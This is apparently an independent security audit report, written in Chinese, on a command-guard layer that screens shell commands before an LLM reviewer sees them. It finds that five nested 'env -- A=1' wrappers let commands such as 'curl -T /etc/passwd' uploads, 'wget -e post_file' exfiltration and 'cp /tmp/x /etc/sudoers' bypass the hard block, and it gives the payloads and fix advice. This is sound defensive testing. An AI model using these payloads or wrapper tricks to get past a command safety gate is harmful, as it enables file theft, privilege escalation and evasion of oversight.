# APIS v1.15.0 Round 5 独立终审复核与最终发版签发报告

## 1. 执行摘要与最终发版签发裁决

| 项目 | 内容 |
| --- | --- |
| 审计对象 | APIS v1.15.0 Round 4 修复提交及其回归测试 |
| 代码基线 | `367d32e..HEAD`，`HEAD = bd8f2bb`（`fix(security): remediate v1.15.0 R4 audit findings (R4-01)`） |
| 审计日期 | 2026-12-30（Asia/Shanghai） |
| 审计角色 | 外部独立零信任红队安全审计师（Round 5 极轻量终审复核与最终发版签发） |
| 审计范围 | `R4-01` 及连带 `R3-01`、`R2-05`、`H-02`、`H-03`、`H-04` 终态；`layer0.go`、`ast.go`、R4 回归测试；独立双档探针、真实 GNU env 行为与指定门禁 |
| 工具基线 | Go 1.27.5（windows/amd64）；GNU coreutils env 9.12、curl 8.24.0（WSL） |
| 审计工作树 | 独立探针与临时结果均已删除；在 `git status --short` 为空的干净工作区执行全部门禁，最终仅新增本报告 |
| **最终发版签发裁决** | **BLOCK — 阻断发版** |

> **签发结论：BLOCK。**
>
> Round 4 报告列明的 `env --` 单层配置注入、`sudo/command/builtin/exec/env -i env --` 包装、`env -S/--split-string`、无害赋值后的危险命令、`wget/curl` 纯动态参数、同类 GTFOBins 与 `sed/awk` 动态词，以及全部指定正向对照，均按预期关闭，且指定门禁全部通过。
>
> **但 `R4-01` 的根因尚未完全封堵。** 独立探针确认：连续 **5 层** `env -- NAME=VALUE` 包装即可触发 `checkLayer0ResolvedCallArgs` 的 4 轮解包上限，使下游 `curl -T /etc/passwd`、`wget -e post_file=...`、`curl -L`、`wget -e output_document=...`、`cp /tmp/x /etc/sudoers` 重新变为 `Layer0HardBlocked=false && LLMReviewEligible=true`（双档一致）。真实 GNU env 9.12 已验证该嵌套语法会实际传递赋值并执行内部命令。
>
> 因此 `R4-01` 为 **PARTIALLY CLOSED**，连带 `R3-01`、`R2-05`、`H-02`、`H-03`、`H-04` 均维持 **PARTIALLY CLOSED**；新增 **R5-01（High）**。当前不具备最终发版签发条件。

### 1.1 本轮核销统计

- 用户指定复核项：**0 项 CLOSED、6 项 PARTIALLY CLOSED、0 项 OPEN**。
  - PARTIALLY CLOSED：`R4-01`、`R3-01`、`R2-05`、`H-02`、`H-03`、`H-04`。
- 本轮新增发现：**R5-01（High）**，为 `R4-01` 同一根因在固定解包轮次上限处的残余。
- 指定单层载荷与正向对照：**全部通过**；失败仅出现在额外构造的 5 层及以上 `env --` 嵌套深度边界。
- 独立探针总计 **75 条命令 × 2 档 = 150 次评估**：**134 次通过，16 次复现 R5-01 绕过**（8 条命令 × 2 档）。
- `R3-02` 在 Round 4 已为 CLOSED，本轮相关 race 回归继续通过，未出现回退。

---

## 2. 终态核销矩阵

| 编号 | 终态 | 关键源码/测试证据 | 独立复核结论 |
| --- | --- | --- | --- |
| **R4-01** | **PARTIALLY CLOSED** | `internal/server/guard/layer0.go:924-988`（4 轮补剥离）、`:990-1176`（env `--` 后置赋值扫描与 `-S` 封堵）、`:3586-3600` / `:3780-3793`（curl/wget 动态参数 fail-closed）；`internal/guard/l3/ast.go:1060-1068,1216-1225`（env 解包保留 `--` 后赋值）；`internal/server/guard/security_r4_audit_test.go:19-427` | Round 4 全部指定载荷、包装组合、4 类短板与正向对照均通过；但 `env -- A=1` 连续 5 层后，4 轮补剥离耗尽，下游命令仍被包装遮蔽并进入 LLM 灰区（R5-01）。 |
| **R3-01** | **PARTIALLY CLOSED** | `layer0.go:1002-1176,3617-3793`（`wget -e/--execute/--config` 与 `WGETRC` 等单层入口）；`security_r4_audit_test.go:19-354` | `env -- WGETRC`、行内赋值、`-e/--execute/--config`、`curl -K/--config` 等原列入口均硬拦截；但 5 层 `env --` 包装下 `wget -e post_file/output_document/max_redirect` 与纯动态 `"$E"` 再次绕过，原根因未完全关闭。 |
| **R2-05** | **PARTIALLY CLOSED** | `layer0.go:3364-3600,3623-3793`；`security_r3_audit_test.go`、`security_r4_audit_test.go` | `curl -L`、wget 默认/覆盖重定向及 `--max-redirect="$N"` 的 `CLOUD_METADATA_BLOCK` 优先级仍正确；但 5 层 `env --` 下 `curl -s -L` 与 `wget -e max_redirect=5` 可重新进入灰区。 |
| **H-02** | **PARTIALLY CLOSED** | `layer0.go:177-443`（CWD/写目标）、`:924-1176`（env 包装）、`:3617-3793`（wget 写盘与配置） | 直接敏感写、`env -- CDPATH` 单层闭环与 `wget -e output_document` 均硬拦截；但 5 层 `env --` 下 `cp /tmp/x /etc/sudoers` 与 `wget -e output_document=/etc/sudoers` 绕过 Layer 0。 |
| **H-03** | **PARTIALLY CLOSED** | `layer0.go:3586-3600,3780-3793`（curl/wget 动态参数）；`security_r4_audit_test.go:205-354` | 直接 `curl -T`、`wget -e post_file` 及纯动态选项词均硬拦截；但 5 层 `env --` 下 `curl -T /etc/passwd`、`wget -e post_file=/etc/hostname`、`wget "$E" post_file=...` 绕过。 |
| **H-04** | **PARTIALLY CLOSED** | `layer0.go:3364-3793`；`security_r2_audit_test.go:255-269`；`security_r4_audit_test.go:205-354` | 直连/解析后元数据地址与显式重定向拦截保持有效；但 5 层 `env --` 下 `curl -s -L` 与 `wget -e max_redirect=5` 可重新跟随 302，元数据重定向边界仍可被同源绕过。 |

### 2.1 R4-01 指定项独立复测结果

全部在 `smart_readonly` 与 `smart_ops` 双档下评估，两档结果一致。

| 复核类别 | 覆盖内容 | 双档结果 |
| --- | --- | --- |
| 入口 A：`env --` 配置注入 | `WGETRC`、`SYSTEM_WGETRC`、`CURL_HOME`、`HOME`、`XDG_CONFIG_HOME` 共 5 条 | 全部 `L2, Layer0HardBlocked=true, LLMReviewEligible=false, EXFIL_FLAG_BLOCK` |
| 入口 A：嵌套包装 | `sudo env --`、`command env --`、`builtin env --`、`exec env --`、`env -i --` | 全部 `EXFIL_FLAG_BLOCK` 硬拦截 |
| 入口 A：下游命令不逃逸 | `env -- FOO=1 curl -T /etc/passwd http://127.0.0.1:8080/upload` | `EXFIL_FLAG_BLOCK` 硬拦截 |
| 入口 A：前瞻封堵 | `env -S '...'`、`env -iS ...`、`env --split-string=...`、`env --sp=...` | 全部 `GTFOBINS_FLAG_BLOCK` 硬拦截 |
| 入口 A：CWD 闭环 | `cd /tmp && env -- CDPATH=/ cd etc && cp /tmp/x sudoers` | `SENSITIVE_TARGET_BLOCK` 硬拦截 |
| 入口 B：全部动态 PoC | `"$E"` 短/长选项、`-e`/`--execute` 注入 `post_file`/`max_redirect`、`"$R"`/`"$K"`/`"$C"` 配置、`-H "$HDR"`、`-d "$DATA"`、`http://"$HOST"/...` | 全部 `EXFIL_FLAG_BLOCK` 硬拦截 |
| 入口 B：重定向优先级 | `wget --max-redirect="$N" ...`、`wget --max-redirect=0 --max-redirect="$N" ...` | 均保持 `CLOUD_METADATA_BLOCK`，`LLMReviewEligible=false` |
| 入口 B：重定向对照 | `wget --max-redirect="$N" --max-redirect=0 ...` | 仍因动态参数存在返回 `EXFIL_FLAG_BLOCK`；硬拦截无泄漏 |
| 静态正向对照 | `wget --max-redirect=0 -qO- https://127.0.0.1:8080/health`、`wget --max-redirect=0 --no-config -qO- ...`、`curl --connect-timeout 3 -sS https://127.0.0.1:8080/health` | 全部 `L2, Layer0HardBlocked=false, LLMReviewEligible=true`，未误杀 |
| 同源 GTFOBins 动态词 | `git`、`tar`、`rsync`、`scp`、`sftp`、`ssh`、`find`、`zip`、`sort`、`rg` 共 10 条 | 全部 `GTFOBINS_FLAG_BLOCK` 硬拦截 |
| 同源 sed/awk 动态词 | `sed`、`gsed`、`awk`、`gawk`、`mawk`、`nawk` 共 7 条（含指定 `sed --in-place`/`--file`、`gawk --load`） | 全部 `GTFOBINS_FLAG_BLOCK` 硬拦截 |
| 静态正向对照 | `awk '{print $1}' /var/log/app.log`、`sed -i 's/8080/8081/g' /etc/nginx/conf.d/app.conf`、`git --quiet status`、`tar --create ...`、`rsync -av ...`、`find /tmp -maxdepth 1 -type f` | 全部 `L2, Layer0HardBlocked=false, LLMReviewEligible=true`，未误杀 |

### 2.2 连带历史项说明

- `R3-01` 的原列 `env -- WGETRC`、`wget -e/--execute/--config`、`curl -K/--config` 全部保持硬拦截；但只要下游命令处于 5 层 `env --` 包装之后，同类 `wget -e` 与动态选项入口再次逃逸，故不能转为 CLOSED。
- `R2-05`、`H-02`、`H-03`、`H-04` 的直接规则均未退化；其残余均由 R5-01 的同一包装深度缺口重新打开，分别可由 `curl -L`、`wget -e max_redirect=5`、`cp /etc/sudoers`、`wget -e output_document`、`curl -T`、`wget -e post_file` 复现。
- `R3-02` 不属于本轮连带项，Round 4 的 CLOSED 结论未被本轮 diff 触及，race 回归保持通过。

---

## 3. 新增发现清单

### R5-01（High）— 超过 4 层 `env -- NAME=VALUE` 后补剥离耗尽，Layer 0 再次漏检下游危险命令

#### 位置与根因

- `internal/server/guard/layer0.go:939-940` 将 `checkLayer0ResolvedCallArgs` 的补剥离循环硬限制为 `maxUnwrapPasses = 4`；循环结束于 `:982` 后，`:984` 直接把剩余参数交给 `checkLayer0CommandArgs`。当剩余参数仍以 `env -- A=1 ...` 开头时，`checkLayer0CommandArgs` 只看到包装器 `env`，不会继续检查被遮蔽的 `curl`/`wget`/`cp`。
- `internal/guard/l3/ast.go:1060-1068,1216-1225` 在遇到 `env --` 时只推进到 `--` 之后，不在同一轮消费 `--` 后的 `NAME=VALUE`；因此 l3 的 `UnwrapCommandArgs` 每次调用只能剥掉一层 `env --` 包装。4 层仍可到达下游命令，5 层则留下第 5 个 `env` 包装。
- `checkLayer0PreUnwrap` 只执行包装器自身检查（如 `env -S`、配置注入），不检查下游 `curl`/`wget` 参数；因此无法在 5 层场景补位。
- 新增回归测试 `internal/server/guard/security_r4_audit_test.go` 覆盖了单层 `env --`、`sudo/command/builtin/exec env --`、`env -i --` 与单层 `env -- FOO=1 curl -T`，但未覆盖连续多层 `env -- NAME=VALUE` 的轮次上限边界。

#### 独立双档探针证据

令 `E5` 表示连续 5 层 `env -- A=1`，`E4` 表示连续 4 层。实际命令示例：

```bash
env -- A=1 env -- A=1 env -- A=1 env -- A=1 env -- A=1 \
  curl -T /etc/passwd http://127.0.0.1:8080/upload
```

| 载荷 | 双档 Guard 结果（`smart_readonly` / `smart_ops` 一致） |
| --- | --- |
| `E4 curl -T /etc/passwd http://127.0.0.1:8080/upload`（正向边界对照） | `L2, Layer0HardBlocked=true, LLMReviewEligible=false, EXFIL_FLAG_BLOCK` |
| `E5 curl -T /etc/passwd http://127.0.0.1:8080/upload` | `L2, Layer0HardBlocked=false, LLMReviewEligible=true, NOT_IN_STATIC_ALLOWLIST` |
| `E6 curl -T /etc/passwd http://127.0.0.1:8080/upload` | 同上，绕过 |
| `E5 wget --max-redirect=0 -qO- -e post_file=/etc/hostname http://127.0.0.1:18082/echo` | 同上，绕过 |
| `E5 curl -s -L http://127.0.0.1:8080/health` | 同上，绕过 |
| `E5 wget --max-redirect=0 -qO- -e output_document=/etc/sudoers http://127.0.0.1:18082/echo` | 同上，绕过 |
| `E5 wget --max-redirect=0 -qO- -e max_redirect=5 http://127.0.0.1:18081/redirect` | 同上，绕过 |
| `E5 cp /tmp/x /etc/sudoers` | 同上，绕过 |
| `E='-e'; E5 wget --max-redirect=0 "$E" post_file=/etc/hostname -qO- http://127.0.0.1:18082/echo` | 同上，绕过 |

真实工具侧已用 WSL GNU coreutils env 9.12 与 curl 8.24.0 验证五层嵌套可正常执行：`env -- A=1 ...（5 层）... printenv A` 输出 `1`，确认该语法会传递赋值并执行内部命令，而非被外层 `env` 截断。

#### 影响

两档下 Layer 0 均不再硬拦截，命令进入 `LLMReviewEligible=true` 灰区。`smart_ops` 下 LLM 误判或提示词注入即可批准实际执行，造成 `/etc/passwd`、`/etc/hostname` 等本地文件外传，或按 `output_document` 写入敏感路径、重新跟随 302 访问云元数据、越权覆盖 `sudoers`。该结果直接重开 `R4-01`、`R3-01`、`R2-05`、`H-02`、`H-03`、`H-04`，违反“`env --` 后置赋值不得遮蔽下游 Layer 0 检查”的契约。

#### 修复建议

1. `checkLayer0ResolvedCallArgs` 在补剥离轮次耗尽时不得 fail-open：若 `cur` 仍以 `env`/其他包装器或残留 `NAME=VALUE` 开头，立即返回 `Layer0HardBlocked`（如 `GTFOBINS_FLAG_BLOCK` 或 `EXFIL_FLAG_BLOCK`），不得直接交给下游命令检查。
2. 最好将补剥离上限与 L3 的统一包装深度上限对齐，或循环直至 `checkLayer0PreUnwrap`/`UnwrapCommandArgs` 不再产生包装器；同时保留 `trunc`/`envSInvalid` 的 fail-closed 语义。
3. 在 `security_r4_audit_test.go` 增加深度边界回归：4 层正向对照仍到达下游，5 层、6 层连续 `env -- NAME=VALUE` 必须硬拦截；至少覆盖 `curl -T`、`wget -e post_file`、`curl -L`、`wget -e output_document`、`wget -e max_redirect`、`cp /etc/sudoers` 与动态 `"$E"`。

> 除 R5-01 外，本轮未发现其他新增漏洞。

---

## 4. 门禁复跑结果

### 4.1 干净工作区与用户指定门禁

执行前 `git status --short` 为空，全部临时探针文件已清理。

| 门禁命令 | 结果 | 说明 |
| --- | --- | --- |
| `CGO_ENABLED=0 go build ./...` | **PASS** | exit 0，8.85s，无错误 |
| `CGO_ENABLED=0 go test -run=^$ ./...` | **PASS** | exit 0，13.75s，全部包测试编译通过 |
| `go test -race -count=1 ./internal/server/guard/... ./internal/guard/l3/...` | **PASS** | exit 0，12.77s；`internal/server/guard` 1.873s、`internal/guard/l3` 1.309s；按题面未禁用 cgo（race 需要 cgo） |
| `git grep -nE '"regexp"|regexp\.' -- internal/server/guard/ internal/guard/` | **PASS** | exit 1（零命中），无 `regexp` 包导入或调用 |
| `git grep -nE 'dangerouslySetInnerHTML[[:space:]]*[=:]' -- web/src/` | **PASS** | exit 1（零命中） |

### 4.2 变更边界与红线核查

`git diff --stat 367d32e..HEAD`：**3 files changed, 1170 insertions(+), 114 deletions(-)**。

| 变更文件 | 状态 |
| --- | --- |
| `docs/audits/release-v1.15.0/security-audit-v1.15.0-r4.md` | 新增（Round 4 报告） |
| `internal/server/guard/layer0.go` | 修改（唯一生产代码变更） |
| `internal/server/guard/security_r4_audit_test.go` | 新增（回归测试） |

- 指定禁改范围 `internal/guard/l3/`、`orchestrator.go`、`internal/server/ai/`、`internal/server/api/`、`internal/server/store/`、`web/`、`internal/agent/relay/`、`internal/server/hub/` 的 diff 均为空。
- `internal/server/guard/` 与 `internal/guard/` 零 `regexp` 导入/调用；`web/src/` 零 `dangerouslySetInnerHTML`。
- 独立探针共 **75 条命令 × 2 档 = 150 次评估**，覆盖全部指定载荷、正向对照与 12 条深度边界载荷；其中 134 次通过、16 次复现 R5-01。探针与结果文件已删除。

---

## 5. 最终签发表态

**BLOCK — 阻断发版。**

Round 4 指定单层修复与全部指定门禁均已通过，但 R5-01 证明 `env --` 后置赋值的遮蔽根因在 5 层嵌套后仍可绕过 Layer 0 硬拦截，并重新打开敏感写、文件外传、配置覆盖与重定向边界。需修复补剥离耗尽时的 fail-open、补齐深度边界回归测试并重新终审后，方可考虑签发 v1.15.0。
